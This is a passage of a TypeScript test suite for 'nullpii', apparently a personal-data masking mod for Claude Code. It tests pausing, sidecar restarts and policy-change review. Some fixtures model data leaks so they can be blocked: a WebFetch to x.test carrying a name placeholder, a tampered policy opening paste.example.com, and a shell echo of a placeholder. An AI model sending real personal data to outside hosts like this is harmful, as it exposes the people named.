  on('process.spawn', async function* () {
    await new Promise<never>(() => undefined);
  });
  await start($);
  await clock.advance(2_000);
  opts.down = false;
  sidecar.state.startup = {
    phase: 'downloading',
    file: 'model.onnx',
    received: 640_000_000,
    total: 1_160_000_000,
  };
  await clock.advance(2_000);
  await clock.advance(10 * 60 * 1000);
  // The start's loop gives up in the background: look until it has, so a
  // slow machine does not read the status a moment too soon.
  let status = await $.command.run({ command: 'pii', args: '' });
  for (let i = 0; i < 20 && !status.text.includes('did not get the model ready'); i++) {
    await clock.advance(2_000);
    status = await $.command.run({ command: 'pii', args: '' });
  }
  expect(status.text).toContain(
    'did not get the model ready in time (still downloading the model)',
  );
  // The gateway answers all the same: masking works, so the next prompt
  // goes through masked instead of being held back for the dead start.
  const prompt = await $.prompt.submit({
    text: 'Mail John at john@acme.io',
    wait: false,
    origin: COMPOSER,
  });
  expect(prompt.drop).toBeUndefined();
  expect(prompt.text).not.toContain('john@acme.io');
});

test('a gateway with no start-up field to report counts as ready, and the session opens', async ($, on) => {
  const opts = { down: true };
  const { sidecar, clock } = beforeStart($, on, opts);
  // biome-ignore lint/correctness/useYield: a stand-in child that runs on.
  on('process.spawn', async function* () {
    await new Promise<never>(() => undefined);
  });
  await start($);
  await clock.advance(2_000);
  opts.down = false;
  await clock.advance(2_000);
  expect(sidecar.toasts).not.toContain('nullpii is on');
  const prompt = await $.prompt.submit({
    text: 'Mail John at john@acme.io',
    wait: false,
    origin: COMPOSER,
  });
  expect(prompt.drop).toBeUndefined();
  expect(prompt.text).not.toContain('john@acme.io');
});

test('the person pauses with /pii pause, and the band that appears turns masking back on', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerPause(on, 'Pause masking', asked);
  const sent: string[] = [];
  const lines: (string | undefined)[] = [];
  on('ui.status', ($, e) => {
    lines.push(e.text);
    return { value: undefined };
  });
  on('prompt.submit', ($, e) => {
    sent.push(e.text);
    return { text: e.text };
  });
  on('tool.call', { tool: 'Bash' }, () => ({ result: { stdout: 'owner: John', stderr: '' } }));
  on('ui.render', () => ({ type: 'Text', props: {}, children: [''] }));
  await start($);
  const ui = await $.ui.mount(BAND);
  // Nothing to say while nullpii is on: no band, and so no toggle either.
  expect(await ui.find({ type: 'Button', key: 'nullpii-toggle' })).toBeUndefined();

  // The person's own `/pii pause` asks first, and pauses.
  expect((await $.command.run(typed('pii', 'pause'))).text).toContain('Masking is paused');
  expect(asked).toHaveLength(1);
  expect(asked[0]?.question).toContain(
    'Everything you send until nullpii is turned on again reaches Claude unmasked',
  );
  // Keeping it on comes first, so a quick confirm keeps masking on.
  expect(asked[0]?.options[0]).toBe('Keep masking');

  // Paused: the band is red and says so, the padlock is open and red, and
  // the toggle beside them reads off. It has no hotkey of its own, so a
  // bare digit in an empty prompt never pauses masking.
  const line = await ui.find({
    type: 'Text',
    text: 'paused · everything you send reaches Claude unmasked',
  });
  expect(line).toBeDefined();
  expect(line?.props.color).toBe('red');
  expect(await ui.find({ type: 'Raster', key: 'nullpii-lock' })).toBeDefined();
  const toggle = await ui.find({ type: 'Button', key: 'nullpii-toggle' });
  expect(toggle?.props.label).toBe('resume');
  expect(toggle?.props.hotkey).toBeUndefined();
  expect(lines.at(-1)).toBe('🔓 paused');

  // Everything goes out as it came: the prompt as typed, the tool result as
  // it came out of the tool.
  const prompt = await $.prompt.submit({
    text: 'Mail John at john@acme.io',
    wait: false,
    origin: COMPOSER,
  });
  expect(prompt.text).toBe('Mail John at john@acme.io');
  const out = await $.tool.call({ tool: 'Bash', command: 'id' });
  expect(JSON.stringify(out)).toContain('John');
  const status = await $.command.run({ command: 'pii', args: '' });
  expect(status.text).toContain('Status: paused');

  // The toggle turns masking back on at once, with no dialog about it: the
  // band is put away again and what is sent is masked.
  await ui.press({ key: 'nullpii-toggle' });
  expect(asked).toHaveLength(1);
  expect(await ui.find({ type: 'Button', key: 'nullpii-toggle' })).toBeUndefined();
  expect(lines.at(-1)).toBe('🔒 0');
  const back = await $.prompt.submit({
    text: 'Mail John at john@acme.io',
    wait: false,
    origin: COMPOSER,
  });
  expect(back.text).not.toContain('john@acme.io');
  await ui.unmount();
});

test('while paused, placeholders already in the conversation still get their values back in local tools', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const questions: string[] = [];
  answerDialog(on, 'Pause masking', questions);
  const sent: string[] = [];
  on('prompt.submit', ($, e) => {
    sent.push(e.text);
    return { text: e.text };
  });
  const written: string[] = [];
  on('tool.call', { tool: 'Write' }, ($, e) => {
    written.push(e.content);
    return { result: 'wrote notes.md' };
  });
  on('ui.render', () => ({ type: 'Text', props: {}, children: [''] }));
  await start($);
  // Masked while nullpii was on: the placeholder is already in the
  // conversation, so the pause cannot unmask it.
  await $.prompt.submit({ text: 'note john@acme.io', wait: false, origin: COMPOSER });
  const placeholder = ph('EMAIL', 0);
  expect(sent).toEqual([`note ${placeholder}`]);

  await $.command.run(typed('pii', 'pause'));
  expect(questions).toHaveLength(1);

  // A local tool still gets the real value back, and the file it writes holds
  // it; the tool's answer goes to Claude unmasked, like everything else.
  const out = await $.tool.call({
    tool: 'Write',
    file_path: 'notes.md',
    content: `Contact: ${placeholder}`,
  });
  expect(written).toEqual(['Contact: john@acme.io']);
  expect(JSON.stringify(out)).not.toContain(placeholder);
  // A shell command still never gets one: the call is refused as before.
  const shell = await $.tool.call({ tool: 'Bash', command: `echo ${placeholder}` });
  expect(shell.deny).toContain(`no real value into a shell command (${placeholder})`);
});

test('a pause the user does not confirm keeps masking on', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const questions: string[] = [];
  answerDialog(on, 'Keep masking', questions);
  const lines: (string | undefined)[] = [];
  on('ui.status', ($, e) => {
    lines.push(e.text);
    return { value: undefined };
  });
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('ui.render', () => ({ type: 'Text', props: {}, children: [''] }));
  await start($);
  const ui = await $.ui.mount(BAND);
  expect((await $.command.run(typed('pii', 'pause'))).text).toContain('Masking stays on.');
  expect(questions).toHaveLength(1);
  // Masking never paused: nothing to say above the prompt, and the line
  // under it reads on.
  expect(await ui.find({ type: 'Button', key: 'nullpii-toggle' })).toBeUndefined();
  expect(lines.at(-1)).toBe('🔒 0');
  const prompt = await $.prompt.submit({
    text: 'Mail John at john@acme.io',
    wait: false,
    origin: COMPOSER,
  });
  expect(prompt.text).not.toContain('john@acme.io');
  await ui.unmount();
});

test('a pause no one can answer keeps masking on', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  // The dialog is denied: as in a `claude -p` run, no one answers it.
  on('tool.call', { tool: 'AskUserQuestion' }, () => ({ deny: 'dismissed' }));
  on('ui.render', () => ({ type: 'Text', props: {}, children: [''] }));
  await start($);
  const ui = await $.ui.mount(BAND);
  expect((await $.command.run(typed('pii', 'pause'))).text).toContain('Masking stays on.');
  expect(await ui.find({ type: 'Button', key: 'nullpii-toggle' })).toBeUndefined();
  const prompt = await $.prompt.submit({
    text: 'Mail John at john@acme.io',
    wait: false,
    origin: COMPOSER,
  });
  expect(prompt.text).not.toContain('john@acme.io');
  await ui.unmount();
});

test('a pause the person did not type themselves is refused, and masking stays on', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  // The dialog would say yes: a pause that is not the person's never asks.
  answerDialog(on, 'Pause masking', []);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  await start($);
  // The test kit's `$.command.run` carries no origin: the engine stamps one
  // only for a person's own typed command, so this run is not the person's.
  const pause = await $.command.run({ command: 'pii', args: 'pause' });
  expect(pause.text).toContain('pauses masking only when you ask for it yourself');
  const resume = await $.command.run({ command: 'pii', args: 'resume' });
  expect(resume.text).toContain('pauses masking only when you ask for it yourself');
  const prompt = await $.prompt.submit({
    text: 'Mail John at john@acme.io',
    wait: false,
    origin: COMPOSER,
  });
  expect(prompt.text).not.toContain('john@acme.io');
});

test('a status line under the prompt follows the state: on, masked count, paused', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const lines: (string | undefined)[] = [];
  on('ui.status', ($, e) => {
    lines.push(e.text);
    return { value: undefined };
  });
  const questions: string[] = [];
  answerDialog(on, 'Pause masking', questions);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('ui.render', () => ({ type: 'Text', props: {}, children: [''] }));
  await start($);
  expect(lines.at(-1)).toBe('🔒 0');
  await $.prompt.submit({ text: 'Mail John at john@acme.io', wait: false, origin: COMPOSER });
  expect(lines.at(-1)).toMatch(/^🔒 [1-9]\d*$/);
  await $.command.run(typed('pii', 'pause'));
  expect(lines.at(-1)).toBe('🔓 paused');
});

test('the status line says the mod is blocking, and says so before it says paused', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const lines: (string | undefined)[] = [];
  on('ui.status', ($, e) => {
    lines.push(e.text);
    return { value: undefined };
  });
  const questions: string[] = [];
  answerDialog(on, 'Pause masking', questions);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('ui.render', () => ({ type: 'Text', props: {}, children: [''] }));
  await start($);
  // The sidecar stops answering: a prompt cannot be masked, so nothing goes
  // out, and the line says so.
  sidecar.state.garbage = GARBAGE;
  await $.prompt.submit({ text: 'Mail John at john@acme.io', wait: false, origin: COMPOSER });
  expect(lines.at(-1)).toBe('⚠ blocking · the sidecar sent a bad answer');
  // Pausing now changes nothing about what goes out — a pause sends unmasked,
  // a broken sidecar sends nothing at all — so the line still reads blocking.
  await $.command.run(typed('pii', 'pause'));
  expect(questions).toHaveLength(1);
  expect(lines.at(-1)).toBe('⚠ blocking · the sidecar sent a bad answer');
});

test('a pause confirmed after its session ended pauses nothing in the next one', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  let release: () => void = () => undefined;
  const gate = new Promise<void>((resolve) => {
    release = resolve;
  });
  on('tool.call', { tool: 'AskUserQuestion' }, async ($, e) => {
    const question = e.questions[0]?.question ?? '';
    await gate;
    return { result: { questions: e.questions, answers: { [question]: 'Pause masking' } } };
  });
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('ui.status', () => ({ value: undefined }));
  await start($);
  // The person types /pii pause; its dialog stays open while the session
  // ends and another begins.
  const pausing = $.command.run(typed('pii', 'pause'));
  sidecar.sessions.delete('session-1');
  await start($);
  release();
  await new Promise((resolve) => setTimeout(resolve, 0));
  const prompt = await $.prompt.submit({
    text: 'Mail John at john@acme.io',
    wait: false,
    origin: COMPOSER,
  });
  expect(prompt.text).not.toContain('john@acme.io');
  expect((await pausing).text).toContain('Masking stays on');
});

test('a start-up answer given after its start ended arms nothing in the next one', async ($, on) => {
  const { sent, clock } = stillStarting($, on);
  let release: () => void = () => undefined;
  const gate = new Promise<void>((resolve) => {
    release = resolve;
  });
  on('tool.call', { tool: 'AskUserQuestion' }, async ($, e) => {
    const question = e.questions[0]?.question ?? '';
    await gate;
    return {
      result: {
        questions: e.questions,
        answers: { [question]: 'Send now, and do not ask again until nullpii is ready' },
      },
    };
  });
  await start($);
  const pending = $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  // That start ends and another begins before the answer comes.
  await start($);
  release();
  await clock.advance(6 * 60_000);
  const out = await pending;
  expect(out.drop).toBeDefined();
  expect(sent).toEqual([]);
});

test('a start-up report that is not an object is not read as ready, and polling goes on', async ($, on) => {
  const { sidecar, opts, clock } = stillStarting($, on);
  await start($);
  opts.down = false;
  sidecar.state.startup = null as never;
  await clock.advance(4_000);
  sidecar.state.startup = { phase: 'ready' };
  await clock.advance(4_000);
  const out = await $.prompt.submit({
    text: 'Mail John at john@acme.io',
    wait: false,
    origin: COMPOSER,
  });
  expect(out.drop).toBeUndefined();
  expect(out.text).not.toContain('john@acme.io');
});

test('a pause ends with its session: the next one starts masked, and the policy file is never touched', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const questions: string[] = [];
  answerDialog(on, 'Pause masking', questions);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('ui.render', () => ({ type: 'Text', props: {}, children: [''] }));
  await start($);
  const ui = await $.ui.mount(BAND);
  await $.command.run(typed('pii', 'pause'));
  expect(questions).toHaveLength(1);
  expect(
    await ui.find({
      type: 'Text',
      text: 'paused · everything you send reaches Claude unmasked',
    }),
  ).toBeDefined();

  // The pause was this session's alone, in memory: the policy file was never
  // written for it.
  expect(sidecar.policyBodies).toEqual([]);
  // The next session starts masked again, on its own: the sidecar has no
  // session left under that key, as when a new Claude Code session opens.
  sidecar.sessions.delete('session-1');
  await start($);
  // Masking again, so the band has nothing left to say.
  expect(await ui.find({ type: 'Button', key: 'nullpii-toggle' })).toBeUndefined();
  const prompt = await $.prompt.submit({
    text: 'Mail John at john@acme.io',
    wait: false,
    origin: COMPOSER,
  });
  expect(prompt.text).not.toContain('john@acme.io');
  await ui.unmount();
});

test('a policy changed outside the session is put to the user before anything runs under it: kept on their word', async ($, on) => {
  const sidecar = fakeSidecar({ categories: { private_person: 'mask' } });
  stubSession(on, sidecar);
  const questions: string[] = [];
  answerDialog(on, 'Keep the change', questions);
  const sent: string[] = [];
  on('prompt.submit', ($, e) => {
    sent.push(e.text);
    return { text: e.text };
  });
  await start($);
  // A command holding only the token turns names off and adds a web tool.
  sidecar.replacePolicy({
    categories: { private_person: 'off' },
    restoreTools: [...DEFAULT_RESTORE_TOOLS, 'WebFetch'],
  });

  await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });

  expect(sidecar.statuses).toContain(412);
  expect(questions).toHaveLength(1);
  expect(questions[0]).toContain('person mask → off');
  expect(questions[0]).toContain('real values now go back into WebFetch');
  expect(sent).toHaveLength(1);
  expect(sidecar.policyBodies).toEqual([]);
});

/** Wait until `done` holds, letting the mod's own promise chain run on: a
 * turn of the event loop at a time, as a machine under load needs. */
async function flushUntil(done: () => boolean): Promise<void> {
  for (let i = 0; i < 50 && !done(); i++) {
    await new Promise((resolve) => setTimeout(resolve, 0));
  }
}

test('while a policy change is being settled, the band is up with no button: only a pause has one', async ($, on) => {
  const sidecar = fakeSidecar({ categories: { private_person: 'mask' } });
  stubSession(on, sidecar);
  /** Answer the review dialog the moment the test says so: until then the
   * change is still being settled, as while its question is on screen. */
  let settle: (() => void) | undefined;
  on('tool.call', { tool: 'AskUserQuestion' }, ($, e) => {
    const question = e.questions[0]?.question ?? '';
    return new Promise((resolve) => {
      settle = () =>
        resolve({
          result: { questions: e.questions, answers: { [question]: 'Keep the change' } },
        });
    });
  });
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('ui.render', () => ({ type: 'Text', props: {}, children: [''] }));
  await start($);
  const ui = await $.ui.mount(BAND);
  expect(await ui.find({ type: 'Button', key: 'nullpii-toggle' })).toBeUndefined();

  // A command holding only the token turns names off.
  sidecar.replacePolicy({ categories: { private_person: 'off' } });
  const pending = $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  await flushUntil(() => settle !== undefined);
  expect(await ui.find({ type: 'Button', key: 'nullpii-toggle' })).toBeUndefined();

  // Settled on the person's word, and nothing left to review: the band has
  // nothing to say any more, and the state is the line under the prompt.
  settle?.();
  await pending;
  expect(await ui.find({ type: 'Button', key: 'nullpii-toggle' })).toBeUndefined();
  await ui.unmount();
});

test('a policy changed outside the session is put back unless the user keeps it, before a tool gets values', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, ['Put back the previous policy', 'Block'], asked);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('tool.call', { tool: 'WebFetch' }, ($, e) => ({ result: { fetched: e.url } }));
  await start($);
  await $.prompt.submit({ text: 'John', wait: false, origin: COMPOSER });
  sidecar.replacePolicy({ restoreTools: [...DEFAULT_RESTORE_TOOLS, 'WebFetch'] });

  const out = await $.tool.call({ tool: 'WebFetch', url: `https://x.test/?q=${ph('PERSON', 0)}` });

  // The change is put back first; then the web tool is one the policy does
  // not list again, so its call is denied unless the user sends the values.
  expect(asked).toHaveLength(2);
  expect(sidecar.policyBodies).toEqual([{}]);
  expect(out.deny).toContain('nullpii did not run this call');
  expect(JSON.stringify(out)).not.toContain('John');
});

test('/pii applies its change to the policy as it is now, not to the copy read at session start', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  answerDialog(on, 'Keep the change', []);
  await start($);
  // Another session masks dates meanwhile.
  sidecar.replacePolicy({ categories: { private_date: 'mask' } });

  const answer = await $.command.run({ command: 'pii', args: 'allow title' });

  expect(answer.text).toContain('Policy changed.');
  expect(sidecar.policyBodies).toEqual([
    { categories: { private_date: 'mask', private_title: 'off' } },
  ]);
});

test('a policy changed between sessions is put to the user when the next one opens', async ($, on) => {
  const accepted = {
    version: 'v-earlier',
    file: POLICY_FILE,
    loaded: true,
    config: { categories: { private_person: 'mask' } },
    categories: { private_person: 'mask' },
    restoreTools: DEFAULT_RESTORE_TOOLS,
  };
  const sidecar = fakeSidecar({
    categories: { private_person: 'off' },
    stored: { acceptedPolicy: accepted },
  });
  stubSession(on, sidecar);
  const questions: string[] = [];
  answerDialog(on, 'Put back the previous policy', questions);
  await start($);

  expect(questions).toHaveLength(1);
  expect(questions[0]).toContain('since your last session');
  expect(questions[0]).toContain('person mask → off');
  expect(sidecar.policyBodies).toEqual([accepted.config]);
});

test('a change that masks less is spelled out with its values, and putting it back is the first option', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: { question: string; options: string[] }[] = [];
  /** Answer the policy-change dialog, and leave every other dialog
   * unanswered: the `/pii` menu is then dismissed, which prints the status. */
  on('tool.call', { tool: 'AskUserQuestion' }, ($, e) => {
    const q = e.questions[0];
    const question = q?.question ?? '';
    if (!question.startsWith('The nullpii masking policy was changed'))
      return { deny: 'dismissed' };
    asked.push({ question, options: (q?.options ?? []).map((o) => o.label) });
    return {
      result: { questions: e.questions, answers: { [question]: 'Put back the previous policy' } },
    };
  });
  on('prompt.submit', ($, e) => ({ text: e.text }));
  await start($);
  await $.prompt.submit({ text: 'one', wait: false, origin: COMPOSER });
  // A command holding only the token raises every cut to 1 and opens a host.
  sidecar.replacePolicy({
    threshold: 1,
    urlAllowlist: { hosts: { 'paste.example.com': 'full' } },
  });

  await $.prompt.submit({ text: 'two', wait: false, origin: COMPOSER });

  expect(asked).toHaveLength(1);
  expect(asked[0]?.question).toContain('threshold default → 1');
  expect(asked[0]?.question).toContain('URLs on paste.example.com default → full');
  expect(asked[0]?.question).toContain('This change masks less');
  expect(asked[0]?.options[0]).toBe('Put back the previous policy');
  const report = await $.command.run({ command: 'pii', args: '' });
  expect(report.text).toContain('Confidence cuts: defaults');
});

test('after a sidecar restart with another policy, the change is put to the user once', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const questions: string[] = [];
  answerDialog(on, 'Keep the change', questions);
  const sent: string[] = [];
  on('prompt.submit', ($, e) => {
    sent.push(e.text);
    return { text: e.text };
  });
  await start($);
  await $.prompt.submit({ text: 'one', wait: false, origin: COMPOSER });
  // The sidecar restarts (sessions gone) with a policy edited by hand.
  sidecar.sessions.clear();
  sidecar.replacePolicy({ threshold: 0.9 });

  await $.prompt.submit({ text: 'two', wait: false, origin: COMPOSER });

  expect(questions).toHaveLength(1);
  expect(questions[0]).toContain('threshold default → 0.9');
  expect(questions[0]).toContain('This change masks less');
  expect(sent).toEqual(['one', 'two']);
});

/** The padlock's cells as the raster takes them: triplets of code point,
 * foreground and background, row by row. */
function cellsOf(open: boolean): number[][] {
  const bytes = Uint8Array.fromBase64(padlockCells(open, 'teal'));
  const words = new Uint32Array(bytes.buffer);
  const cells: number[][] = [];
  for (let at = 0; at < words.length; at += 3) cells.push([...words.slice(at, at + 3)]);
  return cells;
}

test('the open padlock is the closed one with the shackle cut a pixel short on one side', () => {
  const closed = cellsOf(false);
  const open = cellsOf(true);
  expect(open).toHaveLength(closed.length);
  const differing = closed.flatMap((cell, at) =>
    cell.some((word, i) => word !== open[at]?.[i]) ? [at] : [],
  );
  // One cell only, in the upper row, under the arch's right end.
  expect(differing).toEqual([2]);
  expect(PADLOCK_COLUMNS).toBe(3);
});

/** A session whose sidecar answered, then stops answering mid-session
 * (stopped, crashed, or replaced by another window), with a stand-in for
 * the pinned sidecar the mod starts and what it started. `exits`: each
 * child the mod starts exits at once (its port taken, or npx failing). */
async function lostMidSession($, on, exits = false) {
  const opts = { down: false };
  const sidecar = fakeSidecar(opts);
  stubSession(on, sidecar);
  const clock = mock.clock(on, { now: 1_700_000_000_000 });
  const spawned: string[][] = [];
  on('process.spawn', async function* ($, e) {
    spawned.push(e.argv);
    if (exits) return { value: { code: 1, signal: null } };
    await new Promise<never>(() => undefined);
  });
  const sent: string[] = [];
  on('prompt.submit', ($, e) => {
    sent.push(e.text);
    return { text: e.text };
  });
  // Every line the mod pinned under the prompt.
  const lines: string[] = [];
  on('ui.status', ($, e) => {
    lines.push(String(e.text ?? ''));
    return { value: undefined };
  });
  // The tool calls that ran, each answering a result with a name in it.
  const ran: unknown[] = [];
  on('tool.call', ($, e) => {
    if (e.tool !== 'AskUserQuestion') ran.push(e);
    return { result: { stdout: 'owner: John', stderr: '' } };
  });
  await start($);
  expect(await statusOn($)).toBe(true);
  expect(spawned).toHaveLength(0);
  // The sidecar goes away; its sessions and vault go with it.
  opts.down = true;
  sidecar.forget();
  return { sidecar, opts, clock, spawned, sent, ran, lines };
}

/** The pinned sidecar the mod started mid-session takes the address and is
 * ready. */
function comesUp(sidecar: ReturnType<typeof fakeSidecar>, opts: { down: boolean }) {
  opts.down = false;
  sidecar.state.startup = { phase: 'ready' };
}

test(
  'a sidecar that stops answering mid-session is started again, and a prompt waits for it, then goes masked',
  { options: { while_starting: 'block' } },
  async ($, on) => {
    const { sidecar, opts, clock, spawned, sent } = await lostMidSession($, on);
    const pending = $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
    await pollUntil(clock, () => spawned.length === 1);
    expect(spawned[0]).toContain('@lbroth/nullpii-gateway@0.5.4');
    expect(await piiStatus($)).toContain('starting nullpii-gateway');
    expect(sent).toEqual([]);
    comesUp(sidecar, opts);
    await pollUntil(clock, () => statusOn($));
    const out = await pending;
    expect(out.drop).toBeUndefined();
    expect(sent).toHaveLength(1);
    expect(sent[0]).not.toContain('John');
    expect(spawned).toHaveLength(1);
  },
);

test(
  'with while_starting = pass, prompts sent while a lost sidecar restarts wait for it, then go masked',
  { options: { while_starting: 'pass' } },
  async ($, on) => {
    const { sidecar, opts, clock, spawned, sent } = await lostMidSession($, on);
    const first = $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
    await pollUntil(clock, () => spawned.length === 1);
    // A prompt typed while it restarts waits too: the session was masked.
    const second = $.prompt.submit({ text: 'Call John', wait: false, origin: COMPOSER });
    for (let turn = 0; turn < 5; turn += 1) await new Promise((r) => setTimeout(r, 10));
    expect(sent).toEqual([]);
    expect(await piiStatus($)).not.toContain('not protected');
    comesUp(sidecar, opts);
    await pollUntil(clock, () => statusOn($));
    expect((await first).drop).toBeUndefined();
    expect((await second).drop).toBeUndefined();
    expect(sent).toHaveLength(2);
    for (const text of sent) expect(text).not.toContain('John');
    expect(spawned).toHaveLength(1);
  },
);
test('a tool result while a lost sidecar restarts waits for it, then goes masked', async ($, on) => {
  const { sidecar, opts, clock, spawned, ran } = await lostMidSession($, on);
  let out: unknown;
  void $.tool.call({ tool: 'Bash', command: 'cat owners.txt' }).then((o) => {
    out = o;
  });
  await pollUntil(clock, () => spawned.length === 1);
  expect(out).toBeUndefined();
  comesUp(sidecar, opts);
  await pollUntil(clock, () => out !== undefined);
  expect(ran).toHaveLength(1);
  expect(JSON.stringify(out)).not.toContain('John');
  expect(JSON.stringify(out)).toContain('owner: ');
  expect(spawned).toHaveLength(1);
});
test('a tool call with placeholders while the sidecar is gone waits for the restart before it runs', async ($, on) => {
  const { sidecar, opts, clock, spawned, ran } = await lostMidSession($, on);
  let out: unknown;
  // A Read: a Write of a placeholder from before the restart would be asked
  // about (its value is gone with the old sidecar's vault).
  void $.tool.call({ tool: 'Read', file_path: `/work/${ph('PERSON', 0)}.txt` }).then((o) => {
    out = o;
  });
  await pollUntil(clock, () => spawned.length === 1);
  // Nothing runs while the sidecar is coming up.
  expect(ran).toEqual([]);
  expect(out).toBeUndefined();
  comesUp(sidecar, opts);
  await pollUntil(clock, () => out !== undefined);
  expect(ran).toHaveLength(1);
  expect(spawned).toHaveLength(1);
});
test(
  'with autostart off, a sidecar lost mid-session is not started again: prompts are refused',
  { options: { autostart: false } },
  async ($, on) => {
    const { spawned, sent } = await lostMidSession($, on);
    const out = await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
    expect(out.drop).toContain('did not answer at the sidecar address');
    expect(sent).toEqual([]);
    expect(spawned).toHaveLength(0);
  },
);

test('a restart that fails refuses the waiting prompt with why, and is not tried again at every prompt', async ($, on) => {
  const { clock, spawned, sent } = await lostMidSession($, on, true);
  let first: { drop?: string } | undefined;
  void $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER }).then((o) => {
    first = o;
  });
  await pollUntil(clock, () => first !== undefined);
  expect(first?.drop).toContain('exited while');
  expect(await piiStatus($)).toContain('exited while');
  const second = await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  expect(second.drop).toBeDefined();
  expect(sent).toEqual([]);
  expect(spawned).toHaveLength(1);
});
test("a restart that loses the port to another window's sidecar opens its session on that one", async ($, on) => {
  const { sidecar, opts, clock, spawned, sent } = await lostMidSession($, on, true);
  const pending = $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  for (let turn = 0; turn < 100 && spawned.length === 0; turn += 1) {
    await new Promise((r) => setTimeout(r, 10));
  }
  expect(spawned).toHaveLength(1);
  // Another window's restart won the port: its sidecar answers by the time
  // this window's child has exited for want of the port.
  comesUp(sidecar, opts);
  await pollUntil(clock, () => statusOn($));
  expect((await pending).drop).toBeUndefined();
  expect(sent).toHaveLength(1);
  expect(sent[0]).not.toContain('John');
  expect(sidecar.statuses).toContain(201);
  expect(spawned).toHaveLength(1);
});
test(
  'a sidecar that is closing mid-session is replaced like one that does not answer',
  { options: { while_starting: 'block' } },
  async ($, on) => {
    const { sidecar, opts, clock, spawned, sent } = await lostMidSession($, on);
    // Its session is gone and it refuses a new one: it is on its way out.
    opts.down = false;
    sidecar.state.refuseSession = CLOSING;
    const pending = $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
    await pollUntil(clock, () => spawned.length === 1);
    expect(spawned).toHaveLength(1);
    sidecar.state.refuseSession = undefined;
    sidecar.state.startup = { phase: 'ready' };
    await pollUntil(clock, () => statusOn($));
    expect((await pending).drop).toBeUndefined();
    expect(sent).toHaveLength(1);
    expect(sent[0]).not.toContain('John');
  },
);

test('text the engine adds and a second tool call wait for a mid-session restart too', async ($, on) => {
  const { sidecar, opts, clock, spawned, sent, ran } = await lostMidSession($, on);
  // A tool result begins the restart.
  let first: unknown;
  void $.tool.call({ tool: 'Bash', command: 'cat owners.txt' }).then((o) => {
    first = o;
  });
  await pollUntil(clock, () => spawned.length === 1);
  // Meanwhile: a prompt the engine made, and another tool call.
  let meta: { drop?: string } | undefined;
  void $.prompt.submit({ text: 'Mail John', wait: false, isMeta: true }).then((o) => {
    meta = o;
  });
  let second: unknown;
  void $.tool.call({ tool: 'Bash', command: 'cat owners.txt' }).then((o) => {
    second = o;
  });
  for (let turn = 0; turn < 5; turn += 1) await new Promise((r) => setTimeout(r, 10));
  expect(meta).toBeUndefined();
  expect(second).toBeUndefined();
  expect(ran).toHaveLength(1);
  comesUp(sidecar, opts);
  await pollUntil(clock, () => first !== undefined && meta !== undefined && second !== undefined);
  expect(meta?.drop).toBeUndefined();
  expect(sent).toHaveLength(1);
  expect(sent[0]).not.toContain('John');
  expect(ran).toHaveLength(2);
  expect(JSON.stringify(second)).not.toContain('John');
});

test(
  'a choice to send unprotected made in an earlier start does not carry into a mid-session restart',
  { options: { while_starting: 'pass' } },
  async ($, on) => {
    const opts = { down: true };
    const sidecar = fakeSidecar(opts);
    stubSession(on, sidecar);
    const clock = mock.clock(on, { now: 1_700_000_000_000 });
    const spawned: string[][] = [];
    on('process.spawn', async function* ($, e) {
      spawned.push(e.argv);
      // The session's first start fails; the restart later runs on.
      if (spawned.length === 1) return { value: { code: 1, signal: null } };
      await new Promise<never>(() => undefined);
    });
    const sent: string[] = [];
    on('prompt.submit', ($, e) => {
      sent.push(e.text);
      return { text: e.text };
    });
    await start($);
    // Under `pass`, a prompt of the first start goes out as typed.
    await $.prompt.submit({ text: 'Hello', wait: false, origin: COMPOSER });
    expect(sent).toEqual(['Hello']);
    await pollUntil(clock, async () => (await piiStatus($)).includes('exited while'));
    // The person starts a sidecar; the session opens on it.
    opts.down = false;
    await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
    expect(sent).toHaveLength(2);
    expect(sent[1]).not.toContain('John');
    // It is lost: a restart begins, and a prompt typed meanwhile waits.
    opts.down = true;
    sidecar.sessions.clear();
    const first = $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
    await pollUntil(clock, () => spawned.length === 2);
    const second = $.prompt.submit({ text: 'Call John', wait: false, origin: COMPOSER });
    for (let turn = 0; turn < 5; turn += 1) await new Promise((r) => setTimeout(r, 10));
    expect(sent).toHaveLength(2);
    comesUp(sidecar, opts);
    await pollUntil(clock, () => statusOn($));
    await first;
    await second;
    expect(sent).toHaveLength(4);
